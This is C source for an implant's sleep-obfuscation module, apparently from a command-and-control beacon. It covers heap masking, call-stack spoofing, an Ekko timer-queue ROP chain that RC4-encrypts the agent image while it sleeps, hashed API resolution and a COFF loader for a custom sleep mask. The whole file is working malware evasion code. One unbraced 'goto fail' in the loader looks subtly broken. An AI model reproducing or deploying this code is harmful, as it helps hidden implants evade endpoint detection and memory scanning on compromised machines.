#include "config.h"
#include "common.h"
#include "crypto.h"
#include "evasion/sleepmask.h"
#include "evasion/beacon_gate_impl.h"

// LACUNA synthetic-stack dispatch (see transport/http.cc). The Sleep call is
// the deepest dwell point - route it through the spoofer so the sleeping
// stack shows ghost frames instead of raw blob addresses.
#if defined(INCLUDE_EVASION_CALLSTACK_SPOOF) && defined(_WIN64)
#include "evasion/callstack_spoof.h"
#define ES_SPOOFED(inst, fn, n, ...) \
    callstack_spoofed_call((inst), (PVOID)(fn), (n), ##__VA_ARGS__)
#else
#define ghost_chain_plant(inst)      ((void)0)
#define ghost_chain_restore(inst)    ((void)0)
// void-returning callee: the shared value-returning fallback cast is illegal
// on a void expression
#define ES_SPOOFED(inst, fn, n, ...) ((void)(fn)(__VA_ARGS__))
#endif

#ifdef INCLUDE_EVASION_HELLSHALL
#include "evasion/hellshall.h"
#endif

VOID sleep_mask_none(PINSTANCE inst, DWORD ms) {
    ES_SPOOFED(inst, inst->Win32.Sleep, 1, ms);
}

VOID sleep_mask_default(PINSTANCE inst, DWORD ms) {
    // XOR heap records during sleep
    BEACON_INFO* bi = &inst->BeaconInfo;
    if (bi->heap_records) {
        HEAP_RECORD* hr = bi->heap_records;
        while (hr->ptr) {
            xor_bytes((BYTE*)hr->ptr, hr->size, (const BYTE*)bi->mask, MASK_SIZE);
            hr++;
        }
    }

    ES_SPOOFED(inst, inst->Win32.Sleep, 1, ms);

    // Unmask
    if (bi->heap_records) {
        HEAP_RECORD* hr = bi->heap_records;
        while (hr->ptr) {
            xor_bytes((BYTE*)hr->ptr, hr->size, (const BYTE*)bi->mask, MASK_SIZE);
            hr++;
        }
    }
}

// ─── Ekko Sleep: Timer-Queue ROP Chain with Encryption ───
// Encrypts agent image during sleep using SystemFunction032 (RC4),
// executed via NtContinue-based ROP gadgets on timer-queue worker threads.
//
// Adapted for PIC: no globals, all APIs resolved via resolve_function/DJB2,
// all strings via xstr(), all memory via es_malloc/es_free.
// Ekko sleep is x64-only. On x86, the CONTEXT ROP chain would need crafted
// stack frames for each stdcall API (no register-based arg passing), which
// adds significant complexity for minimal gain. Fall back to default mask.
#if SLEEP_MASK_TYPE == MASK_EKKO && defined(_WIN64)

// USTRING for SystemFunction032
typedef struct _USTRING {
    DWORD Length;
    DWORD MaximumLength;
    PVOID Buffer;
} USTRING, *PUSTRING;

// Event types for NtCreateEvent
#define NotificationEvent   0
#define SynchronizationEvent 1

// Ekko context count: 8 CONTEXT structs for the ROP chain
#define EKKO_NUM_CONTEXTS   8

// Function pointer types resolved at runtime
typedef NTSTATUS (NTAPI *fnRtlCreateTimerQueue)(PHANDLE);
typedef NTSTATUS (NTAPI *fnRtlCreateTimer)(HANDLE, PHANDLE, PVOID, PVOID, DWORD, DWORD, ULONG);
typedef NTSTATUS (NTAPI *fnRtlDeleteTimerQueueEx)(HANDLE, HANDLE);
typedef VOID     (WINAPI *fnRtlCaptureContext)(PCONTEXT);
typedef NTSTATUS (NTAPI *fnNtCreateEvent)(PHANDLE, ACCESS_MASK, PVOID, DWORD, BOOLEAN);
typedef NTSTATUS (NTAPI *fnNtSignalAndWaitForSingleObject)(HANDLE, HANDLE, BOOLEAN, PVOID);
typedef NTSTATUS (NTAPI *fnNtContinue)(PCONTEXT, BOOLEAN);
typedef NTSTATUS (NTAPI *fnSystemFunction032)(PUSTRING, PUSTRING);
typedef BOOL     (WINAPI *fnSetEvent)(HANDLE);
typedef DWORD    (WINAPI *fnWaitForSingleObjectEx)(HANDLE, DWORD, BOOL);
typedef BOOL     (WINAPI *fnVirtualProtect_t)(LPVOID, SIZE_T, DWORD, PDWORD);
typedef NTSTATUS (NTAPI *fnNtClose_t)(HANDLE);
typedef ULONG    (NTAPI *fnRtlRandomEx)(PULONG);
typedef ULONG    (NTAPI *fnNtGetTickCount)(VOID);

// WT_EXECUTEINTIMERTHREAD = 0x00000020
#define WT_EXECUTEINTIMERTHREAD 0x00000020

// Generate a random 16-byte encryption key (PIC-safe using RDTSC + LCG)
static VOID ekko_gen_key(PINSTANCE inst) {
    LARGE_INTEGER tsc;
    DWORD seed;

    // Resolve RtlRandomEx if available for better entropy
    xstr(_rrex, "RtlRandomEx");
    fnRtlRandomEx pRtlRandomEx = (fnRtlRandomEx)resolve_function(inst->Modules.Ntdll, hash_string_djb2(_rrex));

    for (int i = 0; i < 16; i += 4) {
        tsc.QuadPart = __rdtsc();
        seed = tsc.LowPart ^ (tsc.HighPart * 0x1337);

        if (pRtlRandomEx) {
            seed = pRtlRandomEx(&seed);
        } else {
            // Fallback: LCG
            seed = seed * 1103515245 + 12345;
        }

        inst->EkkoKey[i]     = (BYTE)((seed >> 0)  & 0xFF);
        inst->EkkoKey[i + 1] = (BYTE)((seed >> 8)  & 0xFF);
        inst->EkkoKey[i + 2] = (BYTE)((seed >> 16) & 0xFF);
        inst->EkkoKey[i + 3] = (BYTE)((seed >> 24) & 0xFF);
    }
}

VOID sleep_mask_ekko(PINSTANCE inst, DWORD ms) {
    USTRING     uKey       = { 0 };
    USTRING     uBuffer    = { 0 };
    HANDLE      EvntTimer  = NULL;
    HANDLE      EvntStart  = NULL;
    HANDLE      EvntEnd    = NULL;
    HANDLE      Queue      = NULL;
    NTSTATUS    NtStatus   = 0;
    HANDLE      Timer      = NULL;
    CONTEXT     CtxInit    = { 0 };
    DWORD       Delay      = 0;
    DWORD       OldProtect = 0;
    CONTEXT*    pContexts  = NULL;

    // ─── Resolve APIs ───
    PVOID ntdll = inst->Modules.Ntdll;
    PVOID k32   = inst->Modules.Kernel32;

    xstr(_rtlctq, "RtlCreateTimerQueue");
    xstr(_rtlct,  "RtlCreateTimer");
    xstr(_rtldtq, "RtlDeleteTimerQueueEx");
    xstr(_rtlcc,  "RtlCaptureContext");
    xstr(_sf032,  "SystemFunction032");
    xstr(_sevt,   "SetEvent");
    xstr(_wfso,   "WaitForSingleObjectEx");
    xstr(_vp,     "VirtualProtect");

    fnRtlCreateTimerQueue   pRtlCreateTimerQueue  = (fnRtlCreateTimerQueue)resolve_function(ntdll, hash_string_djb2(_rtlctq));
    fnRtlCreateTimer        pRtlCreateTimer       = (fnRtlCreateTimer)resolve_function(ntdll, hash_string_djb2(_rtlct));
    fnRtlDeleteTimerQueueEx pRtlDeleteTimerQueueEx = (fnRtlDeleteTimerQueueEx)resolve_function(ntdll, hash_string_djb2(_rtldtq));
    fnRtlCaptureContext     pRtlCaptureContext    = (fnRtlCaptureContext)resolve_function(ntdll, hash_string_djb2(_rtlcc));
    fnSetEvent              pSetEvent             = (fnSetEvent)resolve_function(k32, hash_string_djb2(_sevt));
    fnWaitForSingleObjectEx pWaitForSingleObjectEx = (fnWaitForSingleObjectEx)resolve_function(k32, hash_string_djb2(_wfso));
    fnVirtualProtect_t      pVirtualProtect       = (fnVirtualProtect_t)resolve_function(k32, hash_string_djb2(_vp));

    // SystemFunction032 (RC4) resolution chain (2026-11-09 fix):
    //   1. advapi32 - a forwarder to CRYPTSP.SystemFunction032 on modern
    //      builds; resolves only when cryptsp.dll is already loaded.
    //   2. cryptsp.dll - where SystemFunction032 actually lives now
    //      (cryptbase.dll STOPPED exporting it: modern cryptbase carries only
    //      001-005/028/029/034/036/040/041 - the old fallback silently
    //      returned NULL and Ekko fell back to the default mask every cycle).
    //   3. cryptbase.dll - legacy hosts.
    fnSystemFunction032 pSystemFunction032 = NULL;
    if (inst->Modules.Advapi32)
        pSystemFunction032 = (fnSystemFunction032)resolve_function(inst->Modules.Advapi32, hash_string_djb2(_sf032));
    if (!pSystemFunction032) {
        xstr(_cryptsp, "cryptsp.dll");
        HMODULE hCryptSp = inst->Win32.LoadLibraryA(_cryptsp);
        if (hCryptSp)
            pSystemFunction032 = (fnSystemFunction032)resolve_function(hCryptSp, hash_string_djb2(_sf032));
    }
    if (!pSystemFunction032) {
        xstr(_cryptbase, "cryptbase.dll");
        HMODULE hCryptBase = inst->Win32.LoadLibraryA(_cryptbase);
        if (hCryptBase)
            pSystemFunction032 = (fnSystemFunction032)resolve_function(hCryptBase, hash_string_djb2(_sf032));
    }

    // Resolve NtCreateEvent, NtSignalAndWaitForSingleObject, NtContinue, NtClose
    xstr(_nce,   "NtCreateEvent");
    xstr(_nsaw,  "NtSignalAndWaitForSingleObject");
    xstr(_ncont, "NtContinue");
    xstr(_ncl,   "NtClose");

    fnNtCreateEvent                 pNtCreateEvent              = (fnNtCreateEvent)resolve_function(ntdll, hash_string_djb2(_nce));
    fnNtSignalAndWaitForSingleObject pNtSignalAndWait           = (fnNtSignalAndWaitForSingleObject)resolve_function(ntdll, hash_string_djb2(_nsaw));
    fnNtContinue                    pNtContinue                 = (fnNtContinue)resolve_function(ntdll, hash_string_djb2(_ncont));
    fnNtClose_t                     pNtClose                    = (fnNtClose_t)resolve_function(ntdll, hash_string_djb2(_ncl));

    // Bail if any critical API is missing
    if (!pRtlCreateTimerQueue || !pRtlCreateTimer || !pRtlDeleteTimerQueueEx ||
        !pRtlCaptureContext || !pSetEvent || !pWaitForSingleObjectEx ||
        !pVirtualProtect || !pSystemFunction032 || !pNtCreateEvent ||
        !pNtSignalAndWait || !pNtContinue || !pNtClose) {
        DBG(inst, "[EKKO] API resolution failed, falling back");
        sleep_mask_default(inst, ms);
        return;
    }

    // ─── First-time init ───
    if (!inst->bEkkoInitialized) {
        ekko_gen_key(inst);
        inst->bEkkoInitialized = TRUE;
    }

    // Allocate CONTEXT array on heap (too large for stack in PIC)
    pContexts = (CONTEXT*)es_malloc(inst, sizeof(CONTEXT) * EKKO_NUM_CONTEXTS);
    if (!pContexts) {
        sleep_mask_default(inst, ms);
        return;
    }

    // ─── Determine memory regions to protect ───
    // In standalone PIC mode: encrypt the entire agent image
    PVOID pAgentBase = inst->Base.Buffer;
    SIZE_T szAgent   = inst->Base.Length;

    // If Base.Length is 0, try to discover via VirtualQuery
    if (szAgent == 0 && inst->Win32.VirtualQuery && pAgentBase) {
        MEMORY_BASIC_INFORMATION mbi;
        es_memset(&mbi, 0, sizeof(mbi));
        if (inst->Win32.VirtualQuery(pAgentBase, &mbi, sizeof(mbi))) {
            szAgent = mbi.RegionSize;
        }
    }

    if (!pAgentBase || szAgent == 0) {
        DBG(inst, "[EKKO] No agent base/size, falling back");
        es_free(inst, pContexts);
        sleep_mask_default(inst, ms);
        return;
    }

    // Populate USTRINGS for SystemFunction032
    uKey.Buffer          = inst->EkkoKey;
    uKey.Length           = sizeof(inst->EkkoKey);
    uKey.MaximumLength   = sizeof(inst->EkkoKey);
    uBuffer.Buffer       = pAgentBase;
    uBuffer.Length        = (DWORD)szAgent;
    uBuffer.MaximumLength = (DWORD)szAgent;

    // ─── Mask heap records ───
    BEACON_INFO* bi = &inst->BeaconInfo;
    if (bi->heap_records) {
        HEAP_RECORD* hr = bi->heap_records;
        while (hr->ptr) {
            xor_bytes((BYTE*)hr->ptr, hr->size, (const BYTE*)bi->mask, MASK_SIZE);
            hr++;
        }
    }

    // ─── Create timer queue ───
    NtStatus = pRtlCreateTimerQueue(&Queue);
    if (NtStatus < 0)
        goto LEAVE;

    // Create synchronization events
    NtStatus = pNtCreateEvent(&EvntTimer, EVENT_ALL_ACCESS, NULL, NotificationEvent, FALSE);
    if (NtStatus < 0) goto LEAVE;
    NtStatus = pNtCreateEvent(&EvntStart, EVENT_ALL_ACCESS, NULL, NotificationEvent, FALSE);
    if (NtStatus < 0) goto LEAVE;
    NtStatus = pNtCreateEvent(&EvntEnd, EVENT_ALL_ACCESS, NULL, NotificationEvent, FALSE);
    if (NtStatus < 0) goto LEAVE;

    // ─── Timer 1: RtlCaptureContext → capture worker thread context ───
    Timer = NULL;
    NtStatus = pRtlCreateTimer(Queue, &Timer,
        (PVOID)pRtlCaptureContext, &CtxInit,
        Delay += 100, 0, WT_EXECUTEINTIMERTHREAD);
    if (NtStatus < 0) goto LEAVE;

    // ─── Timer 2: SetEvent → signal main thread that context is captured ───
    Timer = NULL;
    NtStatus = pRtlCreateTimer(Queue, &Timer,
        (PVOID)pSetEvent, EvntTimer,
        Delay += 100, 0, WT_EXECUTEINTIMERTHREAD);
    if (NtStatus < 0) goto LEAVE;

    // Wait for context capture
    pWaitForSingleObjectEx(EvntTimer, INFINITE, FALSE);

    // Adjust captured context: align RSP, set flags
    CtxInit.Rsp -= sizeof(PVOID);
    CtxInit.ContextFlags = CONTEXT_FULL;

    // ─── Populate 8 CONTEXT structs for the ROP chain ───
    for (int i = 0; i < EKKO_NUM_CONTEXTS; i++)
        es_memcpy(&pContexts[i], &CtxInit, sizeof(CONTEXT));

    // ctx[0]: WaitForSingleObjectEx(EvntStart, INFINITE, FALSE) - gate
    pContexts[0].Rip = (DWORD64)pWaitForSingleObjectEx;
    pContexts[0].Rcx = (DWORD64)EvntStart;
    pContexts[0].Rdx = (DWORD64)INFINITE;
    pContexts[0].R8  = (DWORD64)FALSE;

    // ctx[1]: VirtualProtect(pAgentBase, szAgent, PAGE_READWRITE, &OldProtect) - make writable
    pContexts[1].Rip = (DWORD64)pVirtualProtect;
    pContexts[1].Rcx = (DWORD64)pAgentBase;
    pContexts[1].Rdx = (DWORD64)szAgent;
    pContexts[1].R8  = (DWORD64)PAGE_READWRITE;
    pContexts[1].R9  = (DWORD64)&OldProtect;

    // ctx[2]: SystemFunction032(&uBuffer, &uKey) - encrypt agent memory
    pContexts[2].Rip = (DWORD64)pSystemFunction032;
    pContexts[2].Rcx = (DWORD64)&uBuffer;
    pContexts[2].Rdx = (DWORD64)&uKey;

    // ctx[3]: WaitForSingleObjectEx(NtCurrentProcess(), sleeptime, FALSE) - actual sleep
    pContexts[3].Rip = (DWORD64)pWaitForSingleObjectEx;
    pContexts[3].Rcx = (DWORD64)((HANDLE)(LONG_PTR)-1); // NtCurrentProcess()
    pContexts[3].Rdx = (DWORD64)ms;
    pContexts[3].R8  = (DWORD64)FALSE;

    // ctx[4]: SystemFunction032(&uBuffer, &uKey) - decrypt agent memory
    pContexts[4].Rip = (DWORD64)pSystemFunction032;
    pContexts[4].Rcx = (DWORD64)&uBuffer;
    pContexts[4].Rdx = (DWORD64)&uKey;

    // ctx[5]: VirtualProtect(pAgentBase, szAgent, PAGE_EXECUTE_READ, &OldProtect) - restore exec
    pContexts[5].Rip = (DWORD64)pVirtualProtect;
    pContexts[5].Rcx = (DWORD64)pAgentBase;
    pContexts[5].Rdx = (DWORD64)szAgent;
    pContexts[5].R8  = (DWORD64)PAGE_EXECUTE_READ;
    pContexts[5].R9  = (DWORD64)&OldProtect;

    // ctx[6]: VirtualProtect for sleepmask region (if UDRL) - in PIC mode, same as agent
    // Reuse agent base since sleepmask code IS the agent code in standalone mode
    pContexts[6].Rip = (DWORD64)pVirtualProtect;
    pContexts[6].Rcx = (DWORD64)pAgentBase;
    pContexts[6].Rdx = (DWORD64)szAgent;
    pContexts[6].R8  = (DWORD64)PAGE_EXECUTE_READ;
    pContexts[6].R9  = (DWORD64)&OldProtect;

    // ctx[7]: SetEvent(EvntEnd) - signal completion
    pContexts[7].Rip = (DWORD64)pSetEvent;
    pContexts[7].Rcx = (DWORD64)EvntEnd;

    // ─── Queue NtContinue timers for each context ───
    for (int i = 0; i < EKKO_NUM_CONTEXTS; i++) {
        Timer = NULL;
        NtStatus = pRtlCreateTimer(Queue, &Timer,
            (PVOID)pNtContinue, &pContexts[i],
            Delay += 100, 0, WT_EXECUTEINTIMERTHREAD);
        if (NtStatus < 0) goto LEAVE;
    }

    // ─── Fire the chain: signal EvntStart, wait for EvntEnd ───
    NtStatus = pNtSignalAndWait(EvntStart, EvntEnd, FALSE, NULL);

LEAVE:
    // ─── Cleanup ───
    if (Queue)
        pRtlDeleteTimerQueueEx(Queue, (HANDLE)(LONG_PTR)-1); // INVALID_HANDLE_VALUE = wait for completion

    if (EvntTimer) pNtClose(EvntTimer);
    if (EvntStart) pNtClose(EvntStart);
    if (EvntEnd)   pNtClose(EvntEnd);

    if (pContexts) es_free(inst, pContexts);

    // ─── Unmask heap records ───
    if (bi->heap_records) {
        HEAP_RECORD* hr = bi->heap_records;
        while (hr->ptr) {
            xor_bytes((BYTE*)hr->ptr, hr->size, (const BYTE*)bi->mask, MASK_SIZE);
            hr++;
        }
    }
}

#else // SLEEP_MASK_TYPE != MASK_EKKO || !_WIN64

VOID sleep_mask_ekko(PINSTANCE inst, DWORD ms) {
    // Ekko not enabled at compile time - fall back to default mask
    sleep_mask_default(inst, ms);
}

#endif // SLEEP_MASK_TYPE == MASK_EKKO

VOID populate_beacon_info(PINSTANCE inst) {
    BEACON_INFO* bi = &inst->BeaconInfo;
    ALLOCATED_MEMORY savedAm;
    es_memcpy(&savedAm, &bi->allocatedMemory, sizeof(ALLOCATED_MEMORY));
    es_memset(bi, 0, sizeof(BEACON_INFO));
    es_memcpy(&bi->allocatedMemory, &savedAm, sizeof(ALLOCATED_MEMORY));
    bi->version = ES_VERSION;

    if (inst->pfnSleepMask) {
        bi->sleep_mask_ptr = (char*)inst->pfnSleepMask;
        bi->sleep_mask_text_size = inst->dwSleepMaskTextSize;
        bi->sleep_mask_total_size = inst->dwSleepMaskTextSize;
    }

    bi->beacon_ptr = (char*)inst->Base.Buffer;

    LARGE_INTEGER counter;
    counter.QuadPart = __rdtsc();
    DWORD seed = counter.LowPart;
    for (int i = 0; i < MASK_SIZE; i++) {
        seed = seed * 1103515245 + 12345;
        bi->mask[i] = (char)(seed >> 16);
    }
}

#if SLEEP_MASK_TYPE == MASK_UDRL

// little-endian readers (local: _r32 in coff_loader.cc is file-static)
static WORD sm_r16(const BYTE* p) {
    return (WORD)((WORD)p[0] | ((WORD)p[1] << 8));
}
static DWORD sm_r32(const BYTE* p) {
    return (DWORD)p[0] | ((DWORD)p[1] << 8) | ((DWORD)p[2] << 16) | ((DWORD)p[3] << 24);
}
// COFF symbol name: short name inline (8 bytes, NUL-padded) or string-table
static BOOL sm_sym_name(const BYTE* coff, DWORD coff_len, const BYTE* sym,
                        DWORD strtab_off, char* out, DWORD cap) {
    DWORD n = 0;
    if (!(sym[0] | sym[1] | sym[2] | sym[3])) {
        // long name: first 4 bytes zero, next 4 = offset into string table
        DWORD off = sm_r32(sym + 4);
        if (strtab_off + 4 > coff_len) return FALSE;
        DWORD stroff = strtab_off + off;
        if (stroff >= coff_len) return FALSE;
        DWORD len = 0;
        while (stroff + len < coff_len && coff[stroff + len]) len++;
        if (len >= cap) return FALSE;
        for (DWORD i = 0; i <= len; i++) out[i] = (char)coff[stroff + i];
        return TRUE;
    }
    while (n < 8 && sym[n]) n++;
    if (n >= cap) return FALSE;
    for (DWORD i = 0; i <= n; i++) out[i] = (char)sym[i];
    return TRUE;
}

// Minimal persistent COFF loader for the sleepmask object (udrl-kit contract:
// single exported entry `sleep_mask`). Unlike bof_execute_coff this keeps the
// image alive across calls and resolves the named entry instead of `go`.
// Handles: header validation, section copy, symbol lookup for entry_name,
// external-symbol slot table + AMD64 DIR64/REL32 relocations (the same
// boflint set the BOF loader accepts). Zero RWX: RW while linking, RX after.
BOOL sleepmask_load_coff(PINSTANCE inst, BYTE* coff, DWORD coff_len, const char* entry_name) {
    const DWORD COFF_HDR   = 20;
    const DWORD SEC_HDR    = 40;
    const DWORD SYM_SIZE   = 18;
    const DWORD REL_SIZE   = 10;
    if (coff_len < COFF_HDR) return FALSE;
    WORD machine  = (WORD)(coff[0] | (coff[1] << 8));
    WORD nsec     = (WORD)(coff[2] | (coff[3] << 8));
    DWORD symtab  = sm_r32(coff + 8);
    DWORD nsyms   = sm_r32(coff + 12);
    WORD opt_size = (WORD)(coff[16] | (coff[17] << 8));
    if (machine != 0x8664 || opt_size != 0) return FALSE;
    if (!nsec || COFF_HDR + (DWORD)nsec * SEC_HDR > coff_len) return FALSE;
    if (!symtab || symtab + nsyms * SYM_SIZE + 4 > coff_len) return FALSE;
    const BYTE* sect = coff + COFF_HDR;
    const BYTE* symtab_ptr = coff + symtab;
    DWORD strtab_off = symtab + nsyms * SYM_SIZE;

    // layout
    DWORD sec_off[16], sec_size[16];
    if (nsec > 16) return FALSE;
    DWORD image_size = 0, n_ext = 0;
    for (WORD i = 0; i < nsec; i++) {
        const BYTE* s = sect + i * SEC_HDR;
        DWORD vsize = sm_r32(s + 8), rawsz = sm_r32(s + 16), rawptr = sm_r32(s + 20);
        if (rawsz && rawptr + rawsz > coff_len) return FALSE;
        sec_size[i] = vsize > rawsz ? vsize : rawsz;
        sec_off[i]  = (image_size + 15) & ~15u;
        image_size  = sec_off[i] + sec_size[i];
    }
    for (DWORD i = 0; i < nsyms; ) {
        SHORT sn = (SHORT)sm_r16(symtab_ptr + i * SYM_SIZE + 12);
        if (sn == 0 && symtab_ptr[i * SYM_SIZE + 16] != 0x02) n_ext++;  // not weak
        DWORD adv = 1 + symtab_ptr[i * SYM_SIZE + 17];
        if (i + adv > nsyms) return FALSE;
        i += adv;
    }

    DWORD slots_off = image_size;
    DWORD total = ((image_size + 7) & ~7u) + n_ext * 8;
    // dedicated VirtualAlloc pages, NOT the process heap: the image becomes
    // PAGE_EXECUTE_READ after linking, and RX-ing a heap page would corrupt
    // the allocator for every later allocation.
    BYTE* image = (BYTE*)(inst->Win32.VirtualAlloc
        ? inst->Win32.VirtualAlloc(NULL, (SIZE_T)total,
                                   0x3000 /*MEM_COMMIT|RESERVE*/,
                                   0x04 /*PAGE_READWRITE*/)
        : NULL);
    if (!image) { inst->dwSleepMaskFailStep = 8; return FALSE; }
    DWORD ext_idx = 0;

    // externals: MODULE$Function via LoadLibraryA/GetProcAddress; anything
    // else (Beacon* callbacks are not needed by the sleepmask) fails closed.
    char name[160];
    for (DWORD i = 0; i < nsyms; ) {
        const BYTE* sym = symtab_ptr + i * SYM_SIZE;
        SHORT sn = (SHORT)sm_r16(sym + 12);
        if (sn != 0 || sym[16] == 0x02) { i += 1 + sym[17]; continue; }
        if (!sm_sym_name(coff, coff_len, sym, strtab_off, name, (DWORD)sizeof(name)))
            inst->dwSleepMaskFailStep = 10; goto fail;
        {
            const char* core = name;
            if (core[0]=='_'&&core[1]=='_'&&core[2]=='i'&&core[3]=='m'&&core[4]=='p'&&core[5]=='_')
                core += 6;
            const char* dollar = core;
            while (*dollar && *dollar != '$') dollar++;
            if (!*dollar) { inst->dwSleepMaskFailStep = 11; goto fail; }   // sleepmask must not import Beacon* APIs
            char modstr[80];
            DWORD mlen = (DWORD)(dollar - core);
            if (!mlen || mlen >= sizeof(modstr) - 4 || !dollar[1]) { inst->dwSleepMaskFailStep = 12; goto fail; }
            for (DWORD ci = 0; ci <= mlen; ci++) modstr[ci] = core[ci];
            modstr[mlen+0] = '.'; modstr[mlen+1] = 'd';
            modstr[mlen+2] = 'l'; modstr[mlen+3] = 'l'; modstr[mlen+4] = 0;
            HMODULE hm = inst->Win32.LoadLibraryA ? inst->Win32.LoadLibraryA(modstr) : NULL;
            PVOID target = (PVOID)(hm && inst->Win32.GetProcAddress
                ? (PVOID)inst->Win32.GetProcAddress(hm, dollar + 1) : (PVOID)0);
            if (!target) { inst->dwSleepMaskFailStep = 13; goto fail; }
            *(PVOID*)(image + slots_off + ext_idx * 8) = target;
            ext_idx++;
        }
        i += 1 + sym[17];
    }

    // sections
    for (WORD i = 0; i < nsec; i++) {
        const BYTE* s = sect + i * SEC_HDR;
        DWORD rawsz = sm_r32(s + 16), rawptr = sm_r32(s + 20);
        if (rawsz && rawptr) es_memcpy(image + sec_off[i], coff + rawptr, rawsz);
    }

    // relocations (AMD64: 1=DIR64, 4=REL32, 5..9=REL32_1..5)
    for (WORD i = 0; i < nsec; i++) {
        const BYTE* s = sect + i * SEC_HDR;
        DWORD relptr = sm_r32(s + 24), nrel = sm_r16(s + 32);
        if (!nrel || !relptr) continue;
        inst->dwSleepMaskFailStep = 14;
        if (relptr + nrel * REL_SIZE > coff_len) goto fail;
        for (DWORD r = 0; r < nrel; r++) {
            const BYTE* rel = coff + relptr + r * REL_SIZE;
            DWORD rva  = sm_r32(rel);
            DWORD sidx = sm_r32(rel + 4);
            WORD  rtyp = sm_r16(rel + 8);
            if (sidx >= nsyms || rva + 8 > sec_size[i]) { inst->dwSleepMaskFailStep = 15; goto fail; }
            const BYTE* sym = symtab_ptr + sidx * SYM_SIZE;
            SHORT sn = (SHORT)sm_r16(sym + 12);
            unsigned long long addr = 0;
            if (sn == -1) {
                addr = sm_r32(sym + 8);
            } else if (sn >= 1 && sn <= nsec) {
                addr = (unsigned long long)(image + sec_off[sn - 1]) + sm_r32(sym + 8);
            } else if (sn == 0) {
                DWORD k = 0, j = 0;
                for (; j < nsyms; ) {                       // recount ext slot
                    const BYTE* s2 = symtab_ptr + j * SYM_SIZE;
                    SHORT sn2 = (SHORT)sm_r16(s2 + 12);
                    if (sn2 == 0 && s2[16] != 0x02) {
                        if (j == sidx) break;
                        k++;
                    }
                    j += 1 + s2[17];
                }
                if (j >= nsyms) { inst->dwSleepMaskFailStep = 16; goto fail; }
                addr = (unsigned long long)(image + slots_off + k * 8);
                if (rtyp >= 4) addr = *(unsigned long long*)(addr);        // deref slot
            } else { inst->dwSleepMaskFailStep = 17; goto fail; }
            BYTE* P = image + sec_off[i] + rva;
            if (rtyp == 1) *(unsigned long long*)P += addr;
            else if (rtyp >= 4 && rtyp <= 9) {
                DWORD addend = rtyp - 4;
                *(unsigned int*)P = (unsigned int)((unsigned long long)((LONG64)addr - (LONG64)(image + sec_off[i] + rva) - (LONG64)addend));
            } else { inst->dwSleepMaskFailStep = 17; goto fail; }
        }
    }

    // locate entry symbol
    for (DWORD i = 0; i < nsyms; i++) {
        const BYTE* sym = symtab_ptr + i * SYM_SIZE;
        SHORT sn = (SHORT)sm_r16(sym + 12);
        BYTE  cls = sym[16];
        if (sn >= 1 && (cls == 2 || cls == 0x20)) {          // external/section def
            char nm[160];
            if (sm_sym_name(coff, coff_len, sym, strtab_off, nm, (DWORD)sizeof(nm))
                && es_strcmp(nm, entry_name) == 0) {
                BYTE* fn = image + sec_off[sn - 1] + sm_r32(sym + 8);
                DWORD oldp = 0;
                if (inst->Win32.VirtualProtect)
                    inst->Win32.VirtualProtect(image, total, 0x20 /*PAGE_EXECUTE_READ*/,
                                               &oldp);
                inst->pfnSleepMask = (PVOID)fn;
                inst->bSleepMaskLoaded = TRUE;
                return TRUE;
            }
        }
    }
fail:
    if (!inst->dwSleepMaskFailStep) inst->dwSleepMaskFailStep = 99; // entry symbol not found
    if (inst->Win32.VirtualFree) inst->Win32.VirtualFree(image, 0, 0x8000 /*MEM_RELEASE*/);
    return FALSE;
}

VOID sleep_mask_udrl(PINSTANCE inst, DWORD ms) {
    // Load sleepmask COFF on first call
    if (!inst->bSleepMaskLoaded) {
#ifdef SLEEPMASK_COFF_SIZE
        if (SLEEPMASK_COFF_SIZE > 0) {
            BOOL ok = sleepmask_load_coff(inst,
                (BYTE*)SLEEPMASK_COFF, SLEEPMASK_COFF_SIZE, "sleep_mask");
            if (!ok) {
                sleep_mask_none(inst, ms);
                return;
            }
        } else {
            sleep_mask_none(inst, ms);
            return;
        }
#else
        sleep_mask_none(inst, ms);
        return;
#endif
    }

    if (!inst->pfnSleepMask) {
        sleep_mask_none(inst, ms);
        return;
    }

    populate_beacon_info(inst);

    FUNCTION_CALL fc;
    es_memset(&fc, 0, sizeof(FUNCTION_CALL));
    fc.functionPtr = (PVOID)inst->Win32.Sleep;
    fc.function = SLEEP;
    fc.numOfArgs = 1;
    fc.args[0] = (ULONG_PTR)ms;
    fc.bMask = TRUE;

    void* saved_teb = coff_read_teb_user_ptr();
    coff_set_inst_for_mask(inst);

    typedef void (*SLEEPMASK_FN)(PBEACON_INFO, PFUNCTION_CALL);
    SLEEPMASK_FN fn = (SLEEPMASK_FN)inst->pfnSleepMask;
    fn(&inst->BeaconInfo, &fc);

    coff_restore_teb_user_ptr(saved_teb);
}

#endif // SLEEP_MASK_TYPE == MASK_UDRL
